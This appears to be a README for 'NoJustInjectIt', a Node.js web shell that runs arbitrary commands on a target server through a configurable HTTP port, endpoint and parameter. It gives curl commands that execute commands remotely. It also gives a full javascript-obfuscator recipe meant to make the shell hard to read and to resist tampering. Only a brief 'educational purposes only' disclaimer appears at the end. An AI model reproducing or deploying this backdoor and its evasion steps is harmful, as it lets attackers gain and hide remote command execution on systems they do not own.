# With this simple shell, you can execute arbitrary commands on the target server. You just need to specify three parameters.

# Installation

To install, run:

```
npm install express child_process
```

Next, let's get started with the commands:

```
node noJustInjectIt.js --port 4444
```

The --port (-p) parameter specifies the port itself. We can specify any port, but if you don't specify one, NoJustInjectIt uses port 3000 by default.

```
node noJustInjectIt.js --endpoint "code"
```

The --endpoint (-e) parameter specifies the endpoint on which we'll run arbitrary commands. By default, NoJustInjectIt uses the /run endpoint.

```
node noJustInjectIt.js --param "cmd"
```


The --param (-P) parameter specifies the parameter used to accept commands. NoJustInjectIt uses the cmd parameter.

The shell itself supports both GET and POST requests. You can also combine parameters by specifying different ports and endpoints:


```
node noJustInjectIt.js --port 4567 --endpoint "shell" --param "cmd"
```


We can change three parameters simultaneously.

# How to execute commands

<img width="1283" height="1011" alt="изображение" src="https://github.com/user-attachments/assets/57be6e23-171d-40d8-81f9-e53e6b15d8ab" />

For a GET request, simply open a browser. If you launched the shell without parameters, the GET request would look like this:

http://127.0.0.1:3000/run?cmd=whoami

We can also do this without using a browser, using the curl utility:

```
curl "http://127.0.0.1:3000/run?cmd=whoami"
```

<img width="1559" height="931" alt="изображение" src="https://github.com/user-attachments/assets/cb4e5dde-07f5-4ec8-891f-ea7789a7b79f" />
NoJustInjectIt also supports POST requests. Here, you can't execute the request without curl:

```
curl -X POST http://localhost:3000/run -H "Content-Type: application/json" -d '{"cmd": "whoami"}'
```


This request will execute the whoami command on the target machine.

# Code Obfuscation

To obfuscate your code, install javascript-obfuscator with this command:

```
npm install -g javascript-obfuscator
```


Then run:

```
javascript-obfuscator noJustInjectIt.js \
--output noJustInjectIt_obfuscated.js \
--compact true \
--control-flow-flattening true \
--dead-code-injection true \
--string-array-encoding rc4 \
--self-defending true \
--disable-console-output false
```

<img width="1416" height="58" alt="изображение" src="https://github.com/user-attachments/assets/0a93d0ca-7025-4ede-a2dd-67450a48fd72" />

Simple obfuscation will make our code harder to read. The last parameter controls whether the code will break when it's being fixed. After the obfuscation process, you'll have the file you specified in the -o parameter.

# Ethical Considerations

# The shell is intended for educational purposes only. It can only be tested on machines you have legal access to, as well as at various CTF competitions.
